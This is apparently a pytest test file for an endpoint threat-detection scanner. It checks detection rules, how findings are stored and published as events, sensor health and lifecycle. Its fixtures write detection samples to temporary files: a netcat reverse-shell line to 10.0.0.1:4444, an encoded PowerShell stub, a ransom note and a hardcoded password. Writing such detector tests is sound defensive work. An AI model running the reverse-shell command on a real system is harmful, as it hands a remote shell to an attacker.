"""Tests for ETD — Endpoint Threat Defense.

Verifies: content detection rules, process scanning, behavior finding
emission, sensor health, event publishing.
"""

from __future__ import annotations

import os
import tempfile

import pytest

from udl.events.models import EventSeverity, EventType, SubsystemID


class TestEtdContentRules:
    """Tests for built-in content detection rules."""

    def test_detects_powershell_encoded(self, etd, tmp_path):
        """Should detect obfuscated PowerShell payload."""
        f = tmp_path / "malicious.ps1"
        f.write_text("powershell -enc " + "A" * 50)
        findings = etd.scan_file(str(f))
        assert len(findings) >= 1
        assert any(f.rule_id == "PS-ENCODED" for f in findings)

    def test_detects_reverse_shell(self, etd, tmp_path):
        f = tmp_path / "shell.sh"
        f.write_text("nc -e /bin/sh 10.0.0.1 4444")
        findings = etd.scan_file(str(f))
        assert any(f.rule_id == "REVERSE-SHELL" for f in findings)

    def test_detects_ransomware_note(self, etd, tmp_path):
        f = tmp_path / "ransom.txt"
        f.write_text("Your files have been encrypted. Send 1 bitcoin to decrypt.")
        findings = etd.scan_file(str(f))
        assert any(f.rule_id == "RANSOM-NOTE" for f in findings)

    def test_detects_hardcoded_secret(self, etd, tmp_path):
        f = tmp_path / "config.py"
        f.write_text('password = "supersecret123"')
        findings = etd.scan_file(str(f))
        assert any(f.rule_id == "HARDCODED-SECRET" for f in findings)

    def test_clean_file_no_findings(self, etd, tmp_path):
        f = tmp_path / "clean.txt"
        f.write_text("This is a completely normal file with no threats.")
        findings = etd.scan_file(str(f))
        assert len(findings) == 0

    def test_nonexistent_file_returns_empty(self, etd):
        findings = etd.scan_file("/nonexistent/path/file.txt")
        assert findings == []


class TestEtdFindingPersistence:
    """Tests for behavior finding persistence and event publishing."""

    def test_findings_persisted_to_db(self, etd, tmp_path):
        f = tmp_path / "malicious.ps1"
        f.write_text("powershell -enc " + "A" * 50)
        etd.scan_file(str(f))

        findings = etd.get_findings()
        assert len(findings) >= 1
        assert findings[0]["rule_id"] == "PS-ENCODED"

    def test_finding_publishes_event(self, etd, event_bus, tmp_path):
        received = []
        event_bus.subscribe(SubsystemID.ETD, lambda e: received.append(e))

        f = tmp_path / "shell.sh"
        f.write_text("nc -e /bin/sh 10.0.0.1 4444")
        etd.scan_file(str(f))

        assert len(received) >= 1
        assert any(r.event_type == EventType.BEHAVIOR_FINDING for r in received)
        assert any(r.severity == EventSeverity.CRITICAL for r in received)


class TestEtdSensorHealth:
    """Tests for sensor health tracking."""

    def test_sensor_failures_tracked(self, etd):
        """Sensor health should track consecutive failures."""
        # Simulate failures
        etd._sensor_failures["process"] = 2
        etd._report_health()

        # Check health was persisted
        rows = etd.conn.execute(
            "SELECT * FROM etd_sensor_health WHERE sensor_name='process' ORDER BY id DESC LIMIT 1"
        ).fetchall()
        assert len(rows) == 1
        assert rows[0]["status"] == "degraded"  # 2 failures < 3

    def test_sensor_failure_emits_event(self, etd, event_bus):
        received = []
        event_bus.subscribe(SubsystemID.ETD, lambda e: received.append(e))

        etd._sensor_failures["process"] = 3
        etd._emit_sensor_failure("process", "test error")

        assert len(received) >= 1
        assert any(r.severity == EventSeverity.HIGH for r in received)


class TestEtdLifecycle:
    """Tests for ETD start/stop lifecycle.

    start() launches psutil background threads. On Windows, calling
    psutil.process_iter() concurrently with pytest's own process inspection
    causes an access violation. These tests are skipped on Windows unless
    running in an isolated subprocess.
    """

    @pytest.mark.skipif(
        __import__("sys").platform == "win32",
        reason="psutil background thread causes access violation under pytest on Windows",
    )
    def test_start_and_stop(self, etd):
        etd.start()
        assert etd._running is True
        etd.stop()
        assert etd._running is False

    @pytest.mark.skipif(
        __import__("sys").platform == "win32",
        reason="psutil background thread causes access violation under pytest on Windows",
    )
    def test_double_start_is_idempotent(self, etd):
        etd.start()
        etd.start()  # Should not error
        assert etd._running is True
        etd.stop()
